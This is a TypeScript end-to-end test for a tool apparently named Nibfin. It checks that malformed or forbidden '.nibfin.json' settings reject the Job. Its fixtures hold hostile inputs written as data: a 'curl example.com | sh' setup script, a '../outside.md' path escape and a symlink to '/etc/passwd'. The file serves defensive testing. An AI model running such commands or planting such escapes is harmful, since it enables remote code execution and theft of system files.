import { throwIfAborted } from '../src/abort.ts';
import type { KitFor } from './lib/kit.ts';
import type { RuleId, Scenario } from '../src/types.ts';
import { Checks } from './lib/checks.ts';
import { json } from './lib/files.ts';
import type { FixtureFile } from './lib/fixture.ts';
import { close, comments, labels, prepareFixture, writeFixtureContent } from './lib/fixture.ts';
import { agentRan } from './lib/analysis.ts';
import { runnerCount } from './lib/github.ts';
import { message } from './lib/kit.ts';
import type { Kit } from './lib/kit.ts';
import { runFirstJob } from './lib/single.ts';
import { DEADLINE } from './lib/waits.ts';

const SKILL = (path: string) => json({ skills: { shape: { mode: 'extend', path } } });
const NOTE: FixtureFile = { path: '.nibfin/skills/note.md', content: 'Keep the Shape short.\n' };

export interface RejectionCase {
  name: string;
  rule: RuleId;
  files: FixtureFile[];
  /** Everything the Nibfin comment must name; the R7.7 cases require only the rejected skill path (R7.7 sets no wording). */
  names: string[];
}

export const CASES: RejectionCase[] = [
  {
    name: 'JSON syntax error',
    rule: 'R7.2',
    files: [{ path: '.nibfin.json', content: '{"tools": {"node": "22.15.0",\n' }],
    names: ['.nibfin.json'],
  },
  {
    name: 'wrong role name',
    rule: 'R7.5',
    files: [{ path: '.nibfin.json', content: json({ skills: { shap: { mode: 'extend', path: NOTE.path } } }) }, NOTE],
    names: ['.nibfin.json', 'shap', 'accept', 'deliver', 'scope', 'shape'],
  },
  {
    name: 'path outside the workspace',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('../outside.md') }],
    names: ['../outside.md'],
  },
  {
    name: 'symlink escape',
    rule: 'R7.7',
    files: [
      { path: '.nibfin.json', content: SKILL('.nibfin/skills/escape.md') },
      { path: '.nibfin/skills/escape.md', symlink: '/etc/passwd' },
    ],
    names: ['.nibfin/skills/escape.md'],
  },
  {
    name: 'missing file',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('.nibfin/skills/missing.md') }],
    names: ['.nibfin/skills/missing.md'],
  },
  {
    name: 'removed allowedDomains',
    rule: 'R7.4',
    files: [{ path: '.nibfin.json', content: json({ allowedDomains: ['example.com'] }) }],
    names: ['.nibfin.json', 'allowedDomains'],
  },
  {
    name: 'removed writerBackend',
    rule: 'R7.10',
    files: [{ path: '.nibfin.json', content: json({ writerBackend: 'firecracker' }) }],
    names: ['.nibfin.json', 'writerBackend'],
  },
  {
    name: 'dispatch, provider, credential, workflow and script keys',
    rule: 'R7.1',
    files: [
      {
        path: '.nibfin.json',
        content: json({
          provider: 'codex',
          token: 'not-a-token',
          workflow: 'evil.yml',
          scripts: { setup: 'curl example.com | sh' },
        }),
      },
    ],
    names: ['.nibfin.json', 'provider', 'token', 'workflow', 'scripts'],
  },
];

/** Whether the text names the item as a whole word (`shap` inside `shape` does not count). */
export function names(text: string, item: string): boolean {
  const escaped = item.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return new RegExp(`(?<![A-Za-z0-9_])${escaped}(?![A-Za-z0-9_])`).test(text);
}

type Hold = Parameters<Checks['hold']>;

/** How many times one case is opened at most when its Job cannot be paired with a commit written for it. */
export const MAX_ATTEMPTS = 3;

/**
 * What one attempt at a case found:
 * - `judged`: its Job ran on a commit written for this case, so it read this case's
 *   `.nibfin.json`, and `holds` are the case's checks;
 * - `unattributed`: its Job cannot be paired with this case's files (it ran on another
 *   commit, its head commit could not be read, or its container was gone before it could be
 *   inspected), so the Job says nothing about the case and the attempt may be repeated;
 * - `failed`: the attempt itself failed (a timeout, an abort, a failed read), with the reason.
 */
type Attempt =
  | { kind: 'judged'; holds: Hold[] }
  | { kind: 'unattributed'; detail: string }
  | { kind: 'failed'; error: string };

/**
 * Makes one attempt at a case on the commit already written for it: opens its fixture Issue,
 * waits for its first Job and reads the commit that Job ran on. Only when that commit was
 * written for this case (`written` maps each written commit to its case) did the Job read
 * this case's `.nibfin.json`; then the case's checks are made. Which commit Nibfin's run
 * uses is Nibfin's automatic workflow, which e2e does not judge, so a Job on any other or an
 * unreadable commit is returned as `unattributed`, never as the case's failure. It never
 * rejects, and always closes the Issue it opened. `onStarted` is called once the Job
 * container started, so the caller may then write the next case.
 */
async function runAttempt(
  kit: Kit,
  repo: string,
  k: RejectionCase,
  commit: string,
  written: ReadonlyMap<string, string>,
  onStarted: () => void,
): Promise<Attempt> {
  let n: number | undefined;
  try {
    // After an abort no further Issue is opened, so no Nibfin Job is started for nothing.
    throwIfAborted(kit.signal);
    const job = await runFirstJob(kit, repo, {
      title: `e2e config rejection: ${k.name}`,
      file: 'config-rejections',
      deadlineMs: DEADLINE.rejected,
      stage: 'rejected',
      onOpen: (i) => (n = i),
      onStarted,
    });
    n = job.issue;
    const run = job.projection?.runId;
    const at = `${repo}#${n} (run ${run ?? 'unknown'})`;
    if (!run) return { kind: 'unattributed', detail: `${at}: ${job.logError ?? 'the container was gone before it could be inspected'}` };
    const sha = job.log?.job.headSha;
    if (!sha)
      return {
        kind: 'unattributed',
        detail: `${at}: its head commit could not be read (expected commit ${commit}): ${job.logError ?? 'its stage Job names no head commit'}`,
      };
    const owner = written.get(sha);
    if (owner !== k.name)
      return {
        kind: 'unattributed',
        detail: `${at} ran on commit ${sha}, which ${owner === undefined ? 'no case wrote' : `holds the .nibfin.json of case '${owner}'`}, not this case's commit ${commit}`,
      };
    const l = await labels(kit, repo, n);
    const cs = await comments(kit, repo, n);
    const text = cs.map((x) => x.body).join('\n');
    const holds: Hold[] = [[k.rule, `${k.name}: the Issue gets pending`, l.includes('pending'), l.join(', ')]];
    const missing = k.names.filter((s) => !names(text, s));
    holds.push([
      k.rule,
      `${k.name}: the comment names ${k.names.join(', ')}`,
      missing.length === 0,
      missing.length ? `missing ${missing.join(', ')}` : 'all named',
    ]);
    const ran = agentRan(l, cs);
    holds.push([k.rule, `${k.name}: no agent ran`, ran === undefined, ran ?? 'no shaped label, no Shape comment']);
    return { kind: 'judged', holds };
  } catch (error) {
    return { kind: 'failed', error: message(error) };
  } finally {
    if (n !== undefined) await close(kit, repo, n).catch(() => {});
  }
}

/**
 * Runs every case with at most `limit` attempts in flight. The sandbox is quiesced once; then,
 * from a queue that starts in CASES order, each attempt writes its case's files to main and
 * opens its Issue. The next attempt is written only after the previous attempt's Job
 * container started (by then its checkout has fixed the commit it reads) or after that
 * attempt ended before starting. A case is judged only on a Job that ran on a commit written
 * for it; an unattributed attempt puts the case back at the end of the queue, until it had
 * MAX_ATTEMPTS attempts, another attempt (DEADLINE.rejected plus DEADLINE.jobLog) would pass
 * `workEndsAt` (the scenario's work limit, in kit.now() time), or `kit.signal` aborted. Such
 * a case then fails with one `run state:` check listing every attempt and why no further one
 * was made, never with an R7 check. Once `kit.signal` aborts, nothing more is written or
 * opened and the cases not yet attempted fail with the abort reason. Returns each case's
 * holds, by case index.
 */
async function runCases(kit: Kit, repo: string, limit: number, workEndsAt?: number): Promise<Hold[][]> {
  const holds: Hold[][] = CASES.map(() => []);
  /** Each case's unattributed attempts, described. */
  const tries: string[][] = CASES.map(() => []);
  const failed = (i: number, error: unknown) => {
    const k = CASES[i] as RejectionCase;
    holds[i]?.push([k.rule, `${k.name}: the case ran`, false, message(error)]);
  };
  const unjudged = (i: number, why: string) => {
    const k = CASES[i] as RejectionCase;
    const list = (tries[i] ?? []).map((t, a) => `attempt ${a + 1}: ${t}`).join(', ');
    holds[i]?.push([
      k.rule,
      `${k.name}: the case ran`,
      false,
      `run state: no Job could be paired with a commit written for this case (${list}); no further attempt was made: ${why}`,
    ]);
  };
  let first: { commit: string } | undefined;
  try {
    first = await prepareFixture(kit, repo, { files: (CASES[0] as RejectionCase).files });
  } catch (error) {
    CASES.forEach((_, i) => failed(i, error));
    return holds;
  }
  /** Each commit an attempt wrote, with its case's name. */
  const written = new Map<string, string>();
  const settle = (i: number, result: Attempt) => {
    if (result.kind === 'judged') holds[i]?.push(...result.holds);
    else if (result.kind === 'failed') failed(i, result.error);
    else {
      tries[i]?.push(result.detail);
      if ((tries[i]?.length ?? 0) >= MAX_ATTEMPTS) unjudged(i, `${MAX_ATTEMPTS} attempts were made`);
      else if (kit.signal.aborted) unjudged(i, message(kit.signal.reason));
      else if (workEndsAt !== undefined && kit.now() + DEADLINE.rejected + DEADLINE.jobLog > workEndsAt)
        unjudged(i, `another attempt could not end before the scenario's work limit (${new Date(workEndsAt).toISOString()})`);
      else queue.push(i);
    }
  };
  const queue = CASES.map((_, i) => i);
  const inFlight = new Set<Promise<void>>();
  while (queue.length || inFlight.size) {
    if (!queue.length || inFlight.size >= limit) {
      await Promise.race(inFlight);
      continue;
    }
    const i = queue.shift() as number;
    const k = CASES[i] as RejectionCase;
    let commit: string;
    try {
      // After an abort the remaining attempts fail with its reason and main is not written again.
      throwIfAborted(kit.signal);
      commit = first ? first.commit : (await writeFixtureContent(kit, repo, k.files)).commit;
      first = undefined;
    } catch (error) {
      if (tries[i]?.length) unjudged(i, message(error));
      else failed(i, error);
      continue;
    }
    written.set(commit, k.name);
    let started = () => {};
    const start = new Promise<void>((resolve) => (started = resolve));
    const task: Promise<void> = runAttempt(kit, repo, k, commit, written, () => started())
      .then((result) => settle(i, result))
      .finally(() => inFlight.delete(task));
    inFlight.add(task);
    await Promise.race([start, task]);
  }
  return holds;
}

/**
 * Proposal R7.1, R7.2, R7.4, R7.5, R7.7, R7.10: an invalid `.nibfin.json` rejects the Job with a
 * readable diagnostic. The cases' Jobs run together, never more than the Owner Runner count at
 * once. Each case is judged only on a Job that ran on a commit written for it, so on the
 * `.nibfin.json` that Job read; a Job that cannot be paired so is retried, then reported as
 * run state, since which commit Nibfin's run uses is not what these rules judge.
 */
export function configRejections(kitFor: KitFor): Scenario {
  return {
    id: 'config-rejections',
    rules: ['R7.1', 'R7.2', 'R7.4', 'R7.5', 'R7.7', 'R7.10'],
    platforms: ['linux'],
    requires: ['nibfin'],
    async run(ctx) {
      const kit = kitFor(ctx);
      const repo = kit.sandbox.execution;
      const c = new Checks(kit.secrets());
      const limit = Math.max(1, runnerCount(kit.facts));
      // Replayed in CASES order, so the result lists the checks as a sequential run would.
      for (const caseHolds of await runCases(kit, repo, limit, ctx.workEndsAt)) for (const h of caseHolds) c.hold(...h);
      return c.outcome();
    },
  };
}
